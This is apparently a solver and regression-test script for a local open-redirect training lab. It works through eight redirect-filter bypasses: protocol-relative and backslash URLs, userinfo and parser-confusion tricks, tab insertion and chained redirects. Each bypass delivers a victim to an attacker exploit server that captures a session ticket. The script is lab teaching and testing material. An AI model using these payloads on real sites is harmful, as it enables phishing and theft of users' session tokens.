#!/usr/bin/env python3
"""Solves every challenge of the open redirect lab the intended way, over HTTP only.

    python3 labs/open-redirect/tests/solve.py              # all eight
    python3 labs/open-redirect/tests/solve.py tab parser   # only these

Every attack is a link to a door of Usher, opened by the door's regular in a real browser. It is
the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "open-redirect"
APP = os.environ.get("REDIRECT_APP_URL", "http://127.0.0.1:8360")
EXPLOIT = os.environ.get("REDIRECT_EXPLOIT_URL", "http://localhost:8361")
URLS = [APP, EXPLOIT]

HOST = APP.split("//", 1)[1]                 # 127.0.0.1:8360, the site
MINE = EXPLOIT.split("//", 1)[1]             # localhost:8361, the attacker
JSON = {"Accept": "application/json"}


def need(condition, message):
    if not condition:
        raise AssertionError(message)


class Attacker:
    """A guest account on Usher, to try the doors, and the exploit server."""

    def __init__(self):
        self.server = Client(EXPLOIT)
        self.guest = Client(APP, follow=False)
        self.guest.post("/signin")
        self.pages = 0

    def goes(self, door, target):
        """Where the door sends a guest: the Location header, or None if it refuses."""
        reply = self.guest.get("/go/" + door, params={"next": target})
        return reply.headers.get("Location") if reply.status == 302 else None

    def refuses(self, door, *targets):
        for target in targets:
            need(self.goes(door, target) is None, "%s should not send people to %r" % (door, target))

    def send(self, regular, door, target):
        """Stores a page that takes its visitor to the door, sends the regular to it, and returns the ticket that arrives."""
        need(self.goes(door, target), "%s should let %r through" % (door, target))
        self.server.post("/_/clear", headers=JSON)
        self.pages += 1
        path = "/p%d" % self.pages
        link = "%s/go/%s?next=%s" % (APP, door, urllib.parse.quote(target, safe=""))
        body = "<!doctype html><title>Tonight's programme</title><script>location = %s</script>" % json.dumps(link)
        need(self.server.post("/_/save", {"path": path, "body": body, "headers": "Content-Type: text/html; charset=utf-8"}, headers=JSON).json().get("ok"), "the page was not stored")
        need(self.server.post("/_/deliver", {"victim": regular, "path": path}, headers=JSON).json().get("ok"), "could not send %s" % regular)
        deadline = time.monotonic() + 45
        while time.monotonic() < deadline:
            for hit in self.server.get("/_/state.json").json()["hits"]:
                found = FLAG_RE.search(urllib.parse.unquote(hit["uri"]))
                if found:
                    return found.group(0)
            time.sleep(0.7)
        raise AssertionError("%s: %s never arrived at the exploit server with a ticket" % (door, regular))


me = None


def attacker():
    global me
    me = me or Attacker()
    return me


# 1 ---------------------------------------------------------------------------------------
def anywhere():
    """No check at all: next is any address."""
    return attacker().send("ada", "anywhere", EXPLOIT + "/in")


# 2 ---------------------------------------------------------------------------------------
def relative():
    """It starts with a slash. So does //host, which is another site."""
    attacker().refuses("relative", EXPLOIT + "/in")
    return attacker().send("bram", "relative", "//" + MINE + "/in")


# 3 ---------------------------------------------------------------------------------------
def backslash():
    """// is refused. A browser reads /\\ as //."""
    attacker().refuses("backslash", EXPLOIT + "/in", "//" + MINE + "/in")
    return attacker().send("cleo", "backslash", "/\\" + MINE + "/in")


# 4 ---------------------------------------------------------------------------------------
def contains():
    """The address has to mention the site. It can mention it anywhere: in the query string, for one."""
    attacker().refuses("contains", EXPLOIT + "/in", "//" + MINE + "/in")
    return attacker().send("dov", "contains", EXPLOIT + "/in?" + HOST)


# 5 ---------------------------------------------------------------------------------------
def prefix():
    """It starts with the site's address. What comes before an @ is a user name, not a host."""
    attacker().refuses("prefix", EXPLOIT + "/in?" + HOST, "//" + MINE + "/in")
    return attacker().send("esme", "prefix", "http://%s@%s/in" % (HOST, MINE))


# 6 ---------------------------------------------------------------------------------------
def tab():
    """No // and no backslash. A browser takes tabs out of an address before reading it."""
    attacker().refuses("tab", "//" + MINE + "/in", "/\\" + MINE + "/in", EXPLOIT + "/in")
    return attacker().send("finn", "tab", "/\t/" + MINE + "/in")


# 7 ---------------------------------------------------------------------------------------
def parser():
    """parse_url() and the browser disagree about a backslash: for PHP it is part of a password, for the browser it ends the host."""
    attacker().refuses("parser", "http://%s@%s/in" % (HOST, MINE), EXPLOIT + "/in?" + HOST, "//" + MINE + "/in")
    return attacker().send("gwen", "parser", "http://%s\\@%s/in" % (MINE, HOST))


# 8 ---------------------------------------------------------------------------------------
def chain():
    """The check is right. But one page of the site is a redirect of its own, and it passes the ticket on."""
    attacker().refuses("chain", "//" + MINE + "/in", "/\\" + MINE + "/in", "/\t/" + MINE + "/in", EXPLOIT + "/in", "http://%s\\@%s/in" % (MINE, HOST))
    return attacker().send("hana", "chain", "/out?to=" + EXPLOIT + "/in")


CHALLENGES = [
    ("anywhere", anywhere), ("relative", relative), ("backslash", backslash), ("contains", contains),
    ("prefix", prefix), ("tab", tab), ("parser", parser), ("chain", chain),
]


# What must NOT work: a ticket is only a flag for the regular of the door it was made at.
def isolation():
    problems = []
    a = attacker()
    for door in ("anywhere", "relative", "contains"):
        where = a.goes(door, {"anywhere": EXPLOIT + "/in", "relative": "//" + MINE + "/in", "contains": EXPLOIT + "/in?" + HOST}[door]) or ""
        if "ticket=tk_" not in where or FLAG_RE.search(urllib.parse.unquote(where)):
            problems.append("a guest at %s gets %r" % (door, where))
    if Client(APP, follow=False).get("/go/anywhere", params={"next": EXPLOIT + "/in"}).status != 401:
        problems.append("a door hands on somebody who is not signed in")
    for forged in ("ada.0000", "ada." + "0" * 64):
        reply = Client(APP, follow=False).get("/go/anywhere", params={"next": "/welcome"}, headers={"Cookie": "us_member=" + forged})
        if reply.status == 302:
            problems.append("a forged cookie is accepted")
    if Client(APP, follow=False).get("/auth/visit", params={"member": "ada", "pass": "0" * 64}).status != 404:
        problems.append("anybody can sign in as a regular")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
